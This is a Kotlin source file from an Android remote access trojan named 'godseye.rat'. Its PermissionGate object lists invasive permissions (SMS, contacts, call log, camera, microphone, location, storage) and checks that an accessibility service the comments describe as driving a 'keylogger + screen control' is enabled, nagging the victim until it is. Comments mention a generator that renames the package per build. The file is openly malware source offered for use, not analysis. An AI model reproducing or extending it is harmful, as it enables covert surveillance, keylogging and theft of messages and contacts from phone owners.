package com.godseye.rat

import android.Manifest
import android.content.ComponentName
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.Environment
import android.provider.Settings

object PermissionGate {

    private val RUNTIME: Array<String> = buildList {
        add(Manifest.permission.READ_PHONE_STATE)
        add(Manifest.permission.READ_SMS)
        add(Manifest.permission.SEND_SMS)
        add(Manifest.permission.RECEIVE_SMS)
        add(Manifest.permission.READ_CONTACTS)
        add(Manifest.permission.READ_CALL_LOG)
        add(Manifest.permission.CAMERA)
        add(Manifest.permission.RECORD_AUDIO)
        add(Manifest.permission.ACCESS_FINE_LOCATION)
        add(Manifest.permission.ACCESS_COARSE_LOCATION)
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
            add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            add(Manifest.permission.POST_NOTIFICATIONS)
            add(Manifest.permission.READ_MEDIA_IMAGES)
            add(Manifest.permission.READ_MEDIA_VIDEO)
            add(Manifest.permission.READ_MEDIA_AUDIO)
        } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
    }.toTypedArray()

    fun hasAll(ctx: Context): Boolean {
        val runtimeOk = RUNTIME.all {
            ctx.checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED
        }
        // MANAGE_EXTERNAL_STORAGE is a special non-runtime permission on API 30+
        val storageOk = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            Environment.isExternalStorageManager()
        } else true
        // Accessibility drives the keylogger + screen control — nag until on
        val accOk = isAccessibilityEnabled(ctx)
        return runtimeOk && storageOk && accOk
    }

    fun missing(ctx: Context): Array<String> =
        RUNTIME.filter {
            ctx.checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()

    /**
     * Whether the keylogger/screen-control AccessibilityService is enabled.
     * Uses the loaded class name, so it stays correct after the generator
     * renames the package at build time.
     */
    fun isAccessibilityEnabled(ctx: Context): Boolean {
        return try {
            val cn = ComponentName(ctx.packageName, KeylogService::class.java.name)
            val flat = cn.flattenToString()
            val enabled = Settings.Secure.getString(
                ctx.contentResolver,
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            ) ?: return false
            enabled.split(':').any { it.equals(flat, ignoreCase = true) }
        } catch (_: Throwable) { false }
    }
}
